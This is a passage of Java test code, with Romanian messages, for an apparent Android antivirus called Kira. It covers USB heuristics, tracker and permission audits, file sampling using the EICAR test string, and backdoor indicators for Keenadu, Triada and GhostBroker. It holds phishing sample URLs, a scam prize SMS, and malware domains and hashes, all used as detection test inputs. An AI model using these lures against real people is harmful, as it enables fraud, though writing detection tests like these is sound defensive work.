        check(UsbHeuristics.sameMedium("1234-ABCD", "/storage/1234-ABCD") && UsbHeuristics.sameMedium("/storage/A", "/storage/A"), "2.8.0: același card, după cod sau după folder");
        check(!UsbHeuristics.sameMedium("/storage/12", "/storage/1234") && !UsbHeuristics.sameMedium("", "/storage/A") && !UsbHeuristics.sameMedium(null, null), "2.8.0: alt card sau card necunoscut nu e același");

        // 2.8.0: an install card (Fedora…) is full of boot modules: normal; anything more than that stays a finding
        java.util.List<String> fedora = java.util.Arrays.asList("EFI", "boot", "images", "LiveOS"), none = java.util.Arrays.asList("autorun.inf");
        check(UsbHeuristics.installMedium(fedora, none), "2.8.0: card Fedora recunoscut ca mediu de instalare");
        check(UsbHeuristics.installMedium(java.util.Arrays.asList("boot", "efi", "sources"), java.util.Arrays.asList("bootmgr", "setup.exe")), "2.8.0: stick Windows recunoscut ca mediu de instalare");
        check(!UsbHeuristics.installMedium(d, none), "2.8.0: stick obișnuit: nu e mediu de instalare");
        check(!UsbHeuristics.installMedium(java.util.Arrays.asList("boot", "Poze"), none), "2.8.0: doar un folder „boot” nu ajunge");
        check(UsbHeuristics.rootCheck(fedora, none) == null, "2.8.0: autorun.inf pe un card de instalare: normal");
        v = UsbHeuristics.rootCheck(fedora, java.util.Arrays.asList("boot.lnk", "images.exe"));
        check(v != null && v.isThreat(), "2.8.0: viermele USB e găsit și pe un card de instalare");
        Verdict elf = new Verdict();
        elf.add(Verdict.Level.INFO, 10, UsbHeuristics.ELF_ONLY + ".");
        check(UsbHeuristics.normalSystemFile(elf, "boot/grub2/i386-pc/a.mod"), "2.8.0: modul de pornire (doar ELF): normal pe un card de instalare");
        check(!UsbHeuristics.normalSystemFile(elf, "Poze/a.mod") && !UsbHeuristics.normalSystemFile(elf, "boot"), "2.8.0: același program în afara folderelor de pornire rămâne de urmărit");
        elf.add(Verdict.Level.INFO, 5, "Alt semn.");
        check(!UsbHeuristics.normalSystemFile(elf, "boot/a.mod"), "2.8.0: ELF cu încă un semn rămâne de urmărit");
        Verdict bad = new Verdict();
        bad.add(Verdict.Level.MALWARE, 100, UsbHeuristics.ELF_ONLY + ".");
        check(!UsbHeuristics.normalSystemFile(bad, "boot/a.mod"), "2.8.0: un ELF periculos nu e niciodată „normal”");
    }

    // ------------------------------------------------------------------ Kira must not detect its own code

    /** Every string constant of the app's Java code ends up in classes.dex. None of them may trigger a content or YARA rule,
     *  otherwise Kira (and other antiviruses) would flag Kira's own APK. Comments are ignored: they are not in the dex. */
    static void ownCode(File assets, File root) throws Exception {
        ContentRules rules;
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/kira_rules.txt"))) { rules = new ContentRules(in); }
        YaraLite yara;
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/yara/kira_base.yar"))) { yara = new YaraLite(in); }
        java.io.ByteArrayOutputStream lits = new java.io.ByteArrayOutputStream();
        java.util.regex.Pattern lit = java.util.regex.Pattern.compile("\"((?:\\\\.|[^\"\\\\\n])*)\"");
        List<File> src = new ArrayList<File>();
        java.nio.file.Files.walk(new File(root, "app/src/main/java").toPath()).forEach(x -> { if (x.toString().endsWith(".java")) src.add(x.toFile()); });
        for (File f : src) {
            String code = new String(java.nio.file.Files.readAllBytes(f.toPath()), StandardCharsets.UTF_8)
                .replaceAll("(?s)/\\*.*?\\*/", " ").replaceAll("(?m)^\\s*//.*$", " ");
            java.util.regex.Matcher m = lit.matcher(code);
            while (m.find()) {
                String v = m.group(1).replace("\\\\", "\\").replace("\\\"", "\"").replace("\\n", "\n");
                lits.write(v.getBytes(StandardCharsets.UTF_8)); lits.write(0);
            }
        }
        byte[] all = lits.toByteArray();
        ContentRules.Matcher cm = rules.newMatcher(); cm.feed(all, all.length);
        List<String> hits = new ArrayList<String>();
        for (ContentRules.Rule r : cm.matches()) hits.add(r.id);
        YaraLite.Scanner ys = yara.newScanner(); ys.feed(all, all.length);
        for (YaraLite.Rule r : ys.matches(all.length, new byte[0], 0)) hits.add("Y:" + r.name);
        check(hits.isEmpty(), "codul Kira (textele din classes.dex) nu declanșează nicio regulă" + (hits.isEmpty() ? "" : ": " + hits));
    }

    // ------------------------------------------------------------------ 2.6.0: trackers, unjustified permissions, simple view, auto-protection

    /** Minimal dex file: header + string table + type table (all that TrackerDetector reads). */
    static byte[] fakeDex(String... descriptors) {
        int n = descriptors.length;
        int stringsOff = 0x70, typesOff = stringsOff + 4 * n, dataOff = typesOff + 4 * n;
        java.io.ByteArrayOutputStream data = new java.io.ByteArrayOutputStream();
        int[] offs = new int[n];
        for (int i = 0; i < n; i++) {
            offs[i] = dataOff + data.size();
            byte[] b = descriptors[i].getBytes(StandardCharsets.US_ASCII);
            int len = b.length;                       // uleb128 length (1-2 bytes is enough here)
            if (len < 128) data.write(len); else { data.write((len & 0x7f) | 0x80); data.write(len >> 7); }
            data.write(b, 0, b.length); data.write(0);
        }
        byte[] out = new byte[dataOff + data.size()];
        byte[] magic = "dex\n035\0".getBytes(StandardCharsets.US_ASCII);
        System.arraycopy(magic, 0, out, 0, 8);
        putInt(out, 0x38, n); putInt(out, 0x3C, stringsOff); putInt(out, 0x40, n); putInt(out, 0x44, typesOff);
        for (int i = 0; i < n; i++) { putInt(out, stringsOff + 4 * i, offs[i]); putInt(out, typesOff + 4 * i, i); }
        System.arraycopy(data.toByteArray(), 0, out, dataOff, data.size());
        return out;
    }

    static void putInt(byte[] b, int o, int v) { b[o] = (byte) v; b[o + 1] = (byte) (v >> 8); b[o + 2] = (byte) (v >> 16); b[o + 3] = (byte) (v >> 24); }

    static boolean hasTracker(TrackerDetector.Result r, String name) { for (TrackerDetector.Tracker t : r.found) if (t.name.equals(name)) return true; return false; }

    static PermissionAudit.Input app(String pkg, String label, String... perms) {
        PermissionAudit.Input in = new PermissionAudit.Input();
        in.packageName = pkg; in.label = label;
        for (String p : perms) in.requested.add(p.contains(".") ? p : "android.permission." + p);
        return in;
    }

    static void cases260(File assets, File root) throws Exception {
        // ---- trackers
        TrackerDetector td;
        try (InputStream in = new FileInputStream(new File(assets, "lists/trackers.txt"))) { td = new TrackerDetector(in); }
        check(td.size() >= 80, "2.6.0: lista de urmăritori are " + td.size() + " firme");
        byte[] dex = fakeDex("Lcom/appsflyer/AppsFlyerLib;", "Lcom/google/android/gms/ads/AdView;", "Lcom/facebook/appevents/AppEventsLogger;",
            "Lcom/google/firebase/analytics/FirebaseAnalytics;", "Lcom/facebook/react/ReactActivity;", "Lcom/appsflyerx/Foo;",
            "Lcom/google/android/gms/common/api/Api;", "[Lcom/applovin/Foo;", "I", "Lorg/example/MainActivity;");
        TrackerDetector.Result r = td.scanDex(dex);
        check(r.classes == 8, "2.6.0: dex citit: 8 clase (fără tablouri și tipuri primitive), primit " + r.classes);
        check(hasTracker(r, "AppsFlyer") && hasTracker(r, "Google AdMob") && hasTracker(r, "Facebook Analytics (App Events)")
            && hasTracker(r, "Google Firebase Analytics"), "2.6.0: urmăritori găsiți: AppsFlyer, AdMob, Facebook, Firebase " + r.found);
        check(r.found.size() == 4, "2.6.0: React Native (com.facebook.react), com.appsflyerx, Google Play Services și tablourile nu sunt urmăritori " + r.found);
        check(r.has("reclame") && r.has("profilare"), "2.6.0: categoriile reclame + profilare");
        check("com.appsflyer.AppsFlyerLib".equals(r.evidence.get("AppsFlyer")), "2.6.0: dovada (clasa găsită) e păstrată pentru Raportul Pro");
        TrackerDetector.Result id = td.scanDex(fakeDex("Lcom/google/android/gms/ads/identifier/AdvertisingIdClient;"));
        check(id.found.size() == 1 && hasTracker(id, "Google ID de publicitate"), "2.6.0: prefixul cel mai lung câștigă (ID de publicitate, nu AdMob)");
        check(TrackerDetector.dexClassNames("nu e dex".getBytes(StandardCharsets.US_ASCII)) == null, "2.6.0: un fișier care nu e dex e refuzat");
        byte[] broken = fakeDex("Lcom/appsflyer/A;"); putInt(broken, 0x44, 1 << 30);
        check(TrackerDetector.dexClassNames(broken) == null, "2.6.0: dex stricat (tabel în afara fișierului) e refuzat fără excepții");
        check(td.forDomain("t.appsflyer.com") != null && "AppsFlyer".equals(td.forDomain("t.appsflyer.com").name), "2.6.0: domeniu → firmă (t.appsflyer.com → AppsFlyer)");
        check(td.forDomain("appsflyer.com.evil.ro") == null && td.forDomain("example.com") == null, "2.6.0: domenii care doar conțin numele nu sunt atribuite");
        // an APK with two dex files
        File apk = File.createTempFile("kira-trk", ".apk");
        try (java.util.zip.ZipOutputStream z = new java.util.zip.ZipOutputStream(new java.io.FileOutputStream(apk))) {
            z.putNextEntry(new java.util.zip.ZipEntry("classes.dex")); z.write(fakeDex("Lcom/example/Main;")); z.closeEntry();
            z.putNextEntry(new java.util.zip.ZipEntry("classes2.dex")); z.write(fakeDex("Lcom/applovin/sdk/AppLovinSdk;")); z.closeEntry();
            z.putNextEntry(new java.util.zip.ZipEntry("assets/classes.dex")); z.write(fakeDex("Lcom/unity3d/ads/UnityAds;")); z.closeEntry();
        }
        TrackerDetector.Result ar = td.scanApk(apk);
        check(ar.dexFiles == 2 && hasTracker(ar, "AppLovin") && !hasTracker(ar, "Unity Ads"), "2.6.0: APK: se citesc classes*.dex din rădăcină (nu fișiere din assets) " + ar.found);
        apk.delete();
        File real = new File(root, "apk");
        File[] apks = real.listFiles();
        if (apks != null) for (File f : apks) if (f.getName().endsWith(".apk")) {
            TrackerDetector.Result kr = td.scanApk(f);
            check(kr.dexFiles >= 1 && kr.classes > 100 && kr.found.isEmpty() && !kr.limited,
                "2.6.0: dex real (" + f.getName() + "): " + kr.classes + " clase citite, niciun urmăritor în Kira");
            break;
        }

        // ---- unjustified permissions (type of app + AI model)
        PermissionAudit pa;
        try (InputStream t = new FileInputStream(new File(assets, "rules/app_types.txt")); InputStream m = new FileInputStream(new File(assets, "ml/kira_perm.txt"))) {
            pa = new PermissionAudit(t, m);
        }
        check(pa.hasModel() && pa.accuracy > 0.9f && pa.attention > 0 && pa.high > pa.attention, "2.6.0: modelul de permisiuni se încarcă (acuratețe măsurată " + pa.accuracy + ")");
        check(pa.typeCount() >= 30, "2.6.0: " + pa.typeCount() + " tipuri de aplicații");
        PermissionAudit.Report lamp = pa.audit(app("com.super.flashlight", "Super Lanternă", "CAMERA", "READ_SMS", "SEND_SMS", "READ_CONTACTS", "INTERNET"));
        check(lamp.type != null && "flashlight".equals(lamp.type.id) && lamp.level == 2 && lamp.unusualGroups().contains("SMS") && lamp.unusualGroups().contains("contacte"),
            "2.6.0: lanternă care cere SMS și contacte → neobișnuit (nivel 2) " + lamp.unusualGroups());
        boolean camOk = true; for (PermissionAudit.Row row : lamp.unusual) if ("camera".equals(row.perm.group)) camOk = false;
        check(camOk, "2.6.0: camera e normală pentru o lanternă (blițul)");
        PermissionAudit.Report fmk = pa.audit(app("org.findmykids.app", "Findmykids", "READ_CONTACTS", "RECORD_AUDIO", "CAMERA", "ACCESS_FINE_LOCATION",
            "ACCESS_BACKGROUND_LOCATION", "SYSTEM_ALERT_WINDOW", "READ_PHONE_STATE", "QUERY_ALL_PACKAGES"));
        check(fmk.type != null && "parental".equals(fmk.type.id) && fmk.level == 0, "2.6.0: Findmykids = control parental, permisiunile se potrivesc");
        check(fmk.rows.size() == 8, "2.6.0: Findmykids: 8 rânduri scurte, câte unul pe permisiune sensibilă");
        PermissionAudit.Report wa = pa.audit(app("com.whatsapp", "WhatsApp", "READ_CONTACTS", "RECORD_AUDIO", "CAMERA", "READ_SMS", "RECEIVE_SMS", "ACCESS_FINE_LOCATION"));
        check(wa.type != null && "messaging".equals(wa.type.id) && wa.level == 0, "2.6.0: WhatsApp cu contacte, microfon, SMS → normal pentru mesagerie");
        PermissionAudit.Report hh = pa.audit(app("com.huawei.health", "Sănătate", "READ_SMS", "READ_CALL_LOG", "READ_CONTACTS", "ACCESS_FINE_LOCATION", "BODY_SENSORS"));
        check(hh.type != null && "fitness".equals(hh.type.id) && hh.level == 0, "2.6.0: Huawei Health (SMS și apeluri pentru ceas) nu e semnalat (fals pozitiv vechi)");
        PermissionAudit.Input vp = app("com.xyz.player", "Video Player HD", "READ_SMS", "RECEIVE_SMS", "SEND_SMS", "READ_PHONE_STATE");
        check(pa.audit(vp).level == 1, "2.6.0: player video cu SMS cerute dar nepermise → doar notă (nivel 1)");
        vp.granted.add("android.permission.READ_SMS");
        check(pa.audit(vp).level == 2, "2.6.0: același player, cu SMS permise și model AI peste prag → nivel 2");
        PermissionAudit.Report unk = pa.audit(app("com.abc.qwerty", "Qwerty", "READ_SMS", "RECORD_AUDIO"));
        check(unk.type == null && unk.unusual.isEmpty() && unk.level == 0, "2.6.0: tip necunoscut → Kira nu inventează „neobișnuit”");
        PermissionAudit.Input ime = app("com.abc.qwerty", "Qwerty", "RECORD_AUDIO", "READ_CONTACTS"); ime.ime = true;
        PermissionAudit.Report ir = pa.audit(ime);
        check(ir.type != null && "keyboard".equals(ir.type.id) && ir.level == 0, "2.6.0: o tastatură recunoscută după componentă (IME)");
        PermissionAudit.Input sms = app("com.abc.qwerty", "Qwerty", "READ_SMS", "SEND_SMS"); sms.defaultSms = true;
        check(pa.audit(sms).unusual.isEmpty(), "2.6.0: aplicația de SMS implicită poate citi SMS-uri");
        PermissionAudit.Report calc = pa.audit(app("com.example.calc", "Calculator", "INTERNET"));
        check(calc.rows.isEmpty() && calc.level == 0, "2.6.0: calculator fără permisiuni sensibile → listă goală");
        check(pa.modelScore(lamp == null ? null : new java.util.HashSet<String>(java.util.Arrays.asList("android.permission.READ_SMS", "android.permission.SEND_SMS", "android.permission.READ_PHONE_STATE")))
            > pa.modelScore(new java.util.HashSet<String>(java.util.Arrays.asList("android.permission.INTERNET"))), "2.6.0: modelul AI dă mai mult pentru SMS + starea telefonului decât pentru doar internet");
        PermissionAudit.Input gr = app("org.findmykids.app", "Findmykids", "CAMERA", "RECORD_AUDIO", "READ_CONTACTS");
        gr.granted.add("android.permission.RECORD_AUDIO");
        PermissionAudit.Report grr = pa.audit(gr);
        check(grr.rows.get(0).perm.key.endsWith("RECORD_AUDIO") && "permisă".equals(grr.rows.get(0).state), "2.6.0: permisiunile permise apar primele");
        check(lamp.unusual.get(0).explanation().contains("Neobișnuit pentru o lanternă"), "2.6.0: la apăsare: la ce folosește, riscul și de ce e neobișnuit");
        PermissionAudit.Input apkIn = app("com.super.flashlight", "Lanternă", "READ_SMS"); apkIn.installed = false;
        check("cerută".equals(pa.audit(apkIn).rows.get(0).state), "2.6.0: APK neinstalat: starea e „cerută”");
        check(pa.audit(app("ro.x.y", "Lanternă super", "CAMERA")).type != null, "2.6.0: diacriticele din nume nu încurcă (Lanternă)");
        List<PermissionAudit.Line> lines = PermissionAudit.privacyLines(lamp, r);
        boolean adLine = false, unusualLine = false;
        for (PermissionAudit.Line l : lines) { if (l.text.contains("firme de reclame") && l.tone == 2) adLine = true; if (l.text.contains("neobișnuite pentru o lanternă")) unusualLine = true; }
        check(adLine && unusualLine, "2.6.0: rezumatul simplu: „Trimite date la firme de reclame…” și „Cere lucruri neobișnuite…”");
        check(pa.modelText(lamp).contains("NU dovedește"), "2.6.0: textul modelului AI spune cinstit că singur nu dovedește nimic");

        // ---- simple view texts
        Verdict v = new Verdict(); v.kind = "app";
        check("Pare în regulă".equals(v.plainHeadline()), "2.6.0: aplicație curată → „Pare în regulă”");
        v.add(Verdict.Level.INFO, 20, "Ceva.");
        check("Atenție".equals(v.plainHeadline()), "2.6.0: aplicație cu atenționare → „Atenție”");
        Verdict lk = la.analyze("https://paypal-secure-login.com/verify", false);
        check(lk.plainHeadline().startsWith("Link") && lk.plainHeadline().contains("nu-l deschide"), "2.6.0: link periculos → „… nu-l deschide” (" + lk.plainHeadline() + ")");
        check(Verdict.firstSentence("Prima propoziție este destul de lungă aici. A doua propoziție.", 200).equals("Prima propoziție este destul de lungă aici."), "2.6.0: rezumatul ia prima propoziție");
        check(Verdict.firstSentence("cuvânt ".repeat(60), 50).length() <= 51, "2.6.0: rezumatul lung e tăiat la un cuvânt");
        Verdict partial = new Verdict(); partial.kind = "file"; partial.incomplete(Verdict.Status.PARTIAL, "x");
        check("Analiză parțială".equals(partial.plainHeadline()), "2.6.0: analiza parțială nu devine „Fișierul pare curat”");

        // ---- automatic protection: only CONFIRMED malware is isolated automatically
        Verdict conf = new Verdict(); conf.add(Verdict.Level.MALWARE, 100, "hash"); conf.confirmed = true;
        Verdict rules = new Verdict(); rules.add(Verdict.Level.MALWARE, 90, "regulă");
        Verdict susp = new Verdict(); susp.add(Verdict.Level.SUSPICIOUS, 60, "suspect"); susp.confirmed = true;
        check(conf.autoIsolate() && !rules.autoIsolate() && !susp.autoIsolate(), "2.6.0: carantină automată doar pentru malware confirmat (nu pentru reguli Kira sau „Suspect”)");
        ContentRules cr;
        try (InputStream in = new FileInputStream(new File(assets, "rules/kira_rules.txt"))) { cr = new ContentRules(in); }
        check(lk.blockHost != null && lk.blockHost.equals("paypal-secure-login.com"), "2.6.0: site fals PayPal: buton „Blochează în filtru” (" + lk.blockHost + ")");
        Verdict cloud = la.analyze("http://storage.googleapis.com/abcxyz123/qwe987.html#/aHR0cHM6Ly9ldmlsLmV4YW1wbGUvbG9naW4=", false);
        check(cloud.blockHost == null, "2.6.0: storage.googleapis.com nu se blochează niciodată (ar strica Google)");
        check(la.analyze("https://www.paypal.com/signin", false).blockHost == null, "2.6.0: site oficial nu se blochează");
        check(la.analyze("https://bit.ly/3abcd", false).blockHost == null, "2.6.0: scurtătorul de linkuri nu se blochează");

        // ---- AI line in message results
        Verdict m1 = la.analyzeMessage("Felicitări! Ați câștigat un iPhone 15 la tombola noastră. Pentru a-l primi, plătiți taxa de livrare de 9,99 lei aici: https://premiu-castig.top/ro", 1);
        check(m1.aiNote != null && m1.aiNote.startsWith("🤖 Analiza AI:") && m1.aiNote.contains("%"), "2.6.0: linia „🤖 Analiza AI” apare la mesaje (" + m1.aiNote + ")");
        Verdict m2 = la.analyzeMessage("Bună, ajung acasă pe la 7, iau eu pâine și lapte de la magazin.", 0);
        check(m2.aiNote != null && m2.aiNote.contains("nu seamănă"), "2.6.0: mesaj normal: „nu seamănă cu fraudele cunoscute” (" + m2.aiNote + ")");
    }

    /** 2.6.1 (Kyoto, phone test): every tracker visible (complete list on tap), no word "erori" that sounds like Kira has errors. */
    static void cases261(File assets) throws Exception {
        TrackerDetector td;
        try (InputStream in = new FileInputStream(new File(assets, "lists/trackers.txt"))) { td = new TrackerDetector(in); }
        List<String> desc = new ArrayList<String>();
        for (TrackerDetector.Tracker t : td.all()) if (!t.prefixes.isEmpty()) desc.add("L" + t.prefixes.get(0).replace('.', '/') + "/X;");
        TrackerDetector.Result all = td.scanDex(fakeDex(desc.toArray(new String[0])));
        List<PermissionAudit.Line> lines = PermissionAudit.privacyLines(null, all);
        int listed = 0; boolean erori = false, more = false;
        for (PermissionAudit.Line l : lines) {
            if (l.text.contains("erori") || (l.detail != null && l.detail.contains("erori"))) erori = true;
            if (l.text.contains("și încă")) more = true;
            if (l.detail != null) for (String row : l.detail.split("\n")) if (row.startsWith("• ")) listed++;
        }
        check(listed == all.found.size(), "2.6.1: lista completă (la apăsare) are toți cei " + all.found.size() + " urmăritori, primit " + listed);
        check(more, "2.6.1: rândul scurt spune „și încă N (apasă pentru toate)”");
        check(!erori, "2.6.1: niciun text nu mai spune „erori” (părea că Kira are erori)");
        boolean crashLine = false;
        for (PermissionAudit.Line l : lines) if (l.text.startsWith("Rapoarte de blocare") && l.detail.contains("Sentry")) crashLine = true;
        check(crashLine, "2.6.1: rapoartele de blocare (Crashlytics, Sentry) au rândul lor, cu explicație");
    }

    /** 2.6.2 (Paidwork Pro report, 20 Dec): 14 ad networks gave "Pare în regulă, 0/100"; type guessed as e-mail; raw permission names. */
    static void cases262(File assets) throws Exception {
        PermissionAudit pa;
        try (InputStream t = new FileInputStream(new File(assets, "rules/app_types.txt")); InputStream m = new FileInputStream(new File(assets, "ml/kira_perm.txt"))) {
            pa = new PermissionAudit(t, m);
        }
        TrackerDetector td;
        try (InputStream in = new FileInputStream(new File(assets, "lists/trackers.txt"))) { td = new TrackerDetector(in); }
        PermissionAudit.Input pw = app("com.zareklamy", "Paidwork", "INTERNET", "ACCESS_FINE_LOCATION", "ACCESS_COARSE_LOCATION", "CAMERA", "READ_PHONE_STATE",
            "com.google.android.gms.permission.AD_ID", "ACCESS_ADSERVICES_TOPICS", "com.google.android.finsky.permission.BIND_GET_INSTALL_REFERRER_SERVICE");
        pw.category = 7;
        PermissionAudit.Report rep = pa.audit(pw);
        check(rep.type != null && "rewards".equals(rep.type.id) && "nume".equals(rep.typeSource), "2.6.2: Paidwork = aplicație care te plătește, nu e-mail (" + (rep.type == null ? null : rep.type.id) + ")");
        check(rep.adPermissions.size() == 3, "2.6.2: 3 permisiuni doar pentru reclame găsite " + rep.adPermissions);
        PermissionAudit.Input prod = app("com.abc.xyz", "Xyz", "CAMERA"); prod.category = 7;
        PermissionAudit.Report pr = pa.audit(prod);
        check(pr.type != null && "productivity".equals(pr.type.id), "2.6.2: categoria „productivitate” nu mai înseamnă „e-mail”");
        boolean catNote = false;
        for (PermissionAudit.Line l : PermissionAudit.privacyLines(pr, null)) if (l.text.contains("doar după categoria")) catNote = true;
        check(catNote, "2.6.2: când tipul e ghicit doar din categorie, Kira spune că poate fi greșit");

        TrackerDetector.Result ads = td.scanDex(fakeDex("Lcom/google/ads/mediation/AbstractAdViewAdapter;", "Lcom/facebook/ads/internal/X;", "Lcom/applovin/adview/AppLovinAdView;",
            "Lcom/unity3d/ads/UnityAds;", "Lcom/ironsource/mediationsdk/IronSource;", "Lcom/google/firebase/analytics/FirebaseAnalytics;"));
        check(PermissionAudit.privacyGrade(rep, ads) == 2, "2.6.2: 5 rețele de reclame → confidențialitate slabă");
        List<PermissionAudit.Line> lines = PermissionAudit.privacyLines(rep, ads);
        check(lines.get(0).text.startsWith("Confidențialitate: slabă") && lines.get(0).tone == 2 && lines.get(0).detail.contains("Securitatea"),
            "2.6.2: primul rând: „Confidențialitate: slabă — …” cu explicație la apăsare (" + lines.get(0).text + ")");
        TrackerDetector.Result one = td.scanDex(fakeDex("Lcom/google/firebase/crashlytics/CrashlyticsRegistrar;"));
        PermissionAudit.Report clean = pa.audit(app("com.example.calc", "Calculator", "INTERNET"));
        check(PermissionAudit.privacyGrade(clean, one) == 0, "2.6.2: doar rapoarte de blocare → confidențialitate bună");
        check(PermissionAudit.privacyGrade(clean, td.scanDex(fakeDex("Lcom/google/android/gms/ads/AdView;"))) == 1, "2.6.2: o rețea de reclame → medie");

        check("Primește notificări push (Google)".equals(PermissionAudit.plainName("com.google.android.c2dm.permission.RECEIVE", "com.zareklamy")), "2.6.2: RECEIVE (C2DM) = notificări push");
        check(PermissionAudit.plainName("com.zareklamy.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION", "com.zareklamy").startsWith("Internă"), "2.6.2: permisiunea proprie a aplicației = internă");
        check(PermissionAudit.plainName("android.permission.CAMERA", "x").equals("Cameră"), "2.6.2: permisiunile sensibile își păstrează numele");
        check(PermissionAudit.listRank("android.permission.CAMERA", "x") == 0 && PermissionAudit.listRank("com.google.android.gms.permission.AD_ID", "x") == 1
            && PermissionAudit.listRank("android.permission.INTERNET", "x") == 2 && PermissionAudit.listRank("org.foo.BAR", "x") == 3, "2.6.2: lista Pro: sensibile, reclame, normale, altele");
        String[] paidwork = {"BIND_GET_INSTALL_REFERRER_SERVICE", "ACCESS_ADSERVICES_TOPICS", "POST_NOTIFICATIONS", "USE_CREDENTIALS", "FOREGROUND_SERVICE",
            "ACCESS_ADSERVICES_AD_ID", "INTERNET", "ACCESS_NETWORK_STATE", "CREDENTIAL_MANAGER_SET_ORIGIN", "ACCESS_ADSERVICES_ATTRIBUTION", "USE_FINGERPRINT",
            "VIBRATE", "ACCESS_WIFI_STATE", "USE_BIOMETRIC", "WAKE_LOCK"};
        int missing = 0;
        for (String n : paidwork) {
            String full = n.equals("BIND_GET_INSTALL_REFERRER_SERVICE") ? "com.google.android.finsky.permission." + n : "android.permission." + n;
            if (PermissionAudit.plainName(full, "com.zareklamy") == null) missing++;
        }
        check(missing == 0, "2.6.2: toate permisiunile din raportul Paidwork au nume pe înțeles (lipsă " + missing + ")");
    }

    /** 2.6.1 (Kyoto): big files are sampled: start, end and random 1 MB pieces, at least a quarter. */
    static void bigFiles(File assets) throws Exception {
        final long MB = 1024L * 1024;
        java.util.Random rnd = new java.util.Random(7);
        long[][] p = StreamFeeder.plan(200 * MB, rnd);
        long tot = StreamFeeder.planned(p);
        check(tot >= 50 * MB, "fișier de 200 MB: regulile citesc cel puțin 50 MB, primit " + tot / MB + " MB");
        check(p[0][0] == 0 && p[0][1] == 8 * MB, "începutul (8 MB) e citit mereu");
        check(p[p.length - 1][0] == 192 * MB && p[p.length - 1][1] == 200 * MB, "sfârșitul (8 MB) e citit mereu");
        boolean sorted = true;
        for (int i = 1; i < p.length; i++) if (p[i][0] < p[i - 1][1] || p[i][1] <= p[i][0]) sorted = false;
        check(sorted, "bucățile sunt în ordine și nu se suprapun");
        long[][] p2 = StreamFeeder.plan(200 * MB, new java.util.Random(99));
        check(p2[1][0] != p[1][0], "bucățile din mijloc sunt alese la întâmplare (altele la fiecare scanare)");
        check(StreamFeeder.planned(StreamFeeder.plan(20L * 1024 * MB, rnd)) <= StreamFeeder.MAX_SAMPLE, "fișier de 20 GB: cel mult 512 MB citiți de reguli");
        check(StreamFeeder.plan(5 * MB, rnd).length == 1 && StreamFeeder.plan(5 * MB, rnd)[0][1] == 5 * MB, "fișier mic: citit întreg");

        ContentRules rules;
        try (InputStream in = new FileInputStream(new File(assets, "rules/kira_rules.txt"))) { rules = new ContentRules(in); }
        byte[] eicar = EICAR.getBytes(StandardCharsets.ISO_8859_1);
        int size = (int) (100 * MB);
        long[][] plan = StreamFeeder.plan(size, new java.util.Random(3));
        // a) at the end of the file
        byte[] data = new byte[size];
        System.arraycopy(eicar, 0, data, size - 1000, eicar.length);
        ContentRules.Matcher m = rules.newMatcher();
        ByteArrayInputStream in = new ByteArrayInputStream(data);
        long fed = StreamFeeder.feedSampled(m, null, in, 0, plan, null);
        check(hasRule(m, "EICAR_TEST"), "fișier mare: virusul de la sfârșit e găsit");
        check(in.available() == 0, "fișier mare: tot fișierul e citit (amprenta SHA-256 vede tot)");
        check(fed == StreamFeeder.planned(plan), "regulile primesc exact bucățile planificate");
        // b) inside a random middle piece
        data = new byte[size];
        System.arraycopy(eicar, 0, data, (int) plan[2][0] + 100, eicar.length);
        m = rules.newMatcher();
        StreamFeeder.feedSampled(m, null, new ByteArrayInputStream(data), 0, plan, null);
        check(hasRule(m, "EICAR_TEST"), "fișier mare: virusul dintr-o bucată din mijloc e găsit");
        // c) split over a gap: must NOT be stitched together from two far-apart pieces
        long[][] gap = {{0, 1000}, {5000, 6000}};
        data = new byte[8000];
        System.arraycopy(eicar, 0, data, 1000 - 30, 30);
        System.arraycopy(eicar, 30, data, 5000, eicar.length - 30);
        m = rules.newMatcher();
        StreamFeeder.feedSampled(m, null, new ByteArrayInputStream(data), 0, gap, null);
        check(!hasRule(m, "EICAR_TEST"), "două bucăți depărtate nu se lipesc (fără potriviri false)");
    }

    // ------------------------------------------------------------------ 2.7.0: firmware backdoors, GhostBroker

    static void cases270(File assets) throws Exception {
        SystemDefense d;
        try (InputStream in = new FileInputStream(new File(assets, "lists/backdoor_iocs.txt"))) { d = new SystemDefense(in); }
        check(d.domainCount() >= 150 && d.hashCount() >= 100, "2.7.0: lista de indicatori se încarcă (" + d.domainCount() + " domenii, " + d.hashCount() + " amprente)");
        check(d.domain("keepgo123.com") != null && d.domain("api.keepgo123.com.") != null, "2.7.0: server Keenadu găsit, și pe subdomenii");
        check(d.domain("keepgo123.com.evil.example") == null && d.domain("google.com") == null && d.domain("aliyuncs.com") == null,
            "2.7.0: domeniile obișnuite / găzduirea comună nu sunt blocate întregi");
        check(d.hash("BCCD56A6B6C9496FF1ACD40628EDD25E") != null && d.hash("bccd56a6b6c9496ff1acd40628edd25e").family.contains("libandroid_runtime"),
            "2.7.0: libandroid_runtime.so infectat (Keenadu) recunoscut după MD5");
        check(d.hash("b6da1611b0c069e449b3f497ea55b59e7a9f3271ff2b208485d8f1f86f46c9c4") != null, "2.7.0: GhostBroker recunoscut după SHA-256 (ESET)");
        check(d.aospCert("C8:A2:E9:BC:CF:59:7C:2F:B6:DC:66:BE:E2:93:FC:13:F2:FC:47:EC:77:BC:6B:2B:0D:52:C1:1F:51:19:2A:B8") != null, "2.7.0: cheia publică de test AOSP recunoscută");
        java.util.Map<String, String> props = SystemDefense.parseGetprop("[ro.boot.verifiedbootstate]: [yellow]\n[os.config.ppgl.status]: [1]\n[ro.product.model]: [Pixel 8]\n[empty]: []\n");
        check("yellow".equals(props.get("ro.boot.verifiedbootstate")) && "".equals(props.get("empty")), "2.7.0: ieșirea getprop citită corect");
        check(d.propHits(props).size() == 1 && d.propHits(props).get(0).contains("Triada"), "2.7.0: proprietatea pusă de Triada găsită");
        props.remove("os.config.ppgl.status");
        check(d.propHits(props).isEmpty(), "2.7.0: telefon curat: nicio proprietate Triada");
        check(d.model("T811M") != null && d.model("Pixel 8") == null, "2.7.0: model din raportul public (Alldocube) recunoscut, Pixel nu");

        long now = new java.text.SimpleDateFormat("yyyy-MM-dd").parse("2026-12-21").getTime();
        SystemDefense.Device gos = new SystemDefense.Device();
        gos.props = props; gos.securityPatch = "2026-12-05"; gos.buildTags = "release-keys"; gos.now = now;
        SystemDefense.Health hg = SystemDefense.health(gos);
        check(hg.score == 100 && hg.minus.isEmpty(), "2.7.0: GrapheneOS (bootloader blocat cu cheie proprie, la zi) = 100, fără penalizări");
        SystemDefense.Device bad = new SystemDefense.Device();
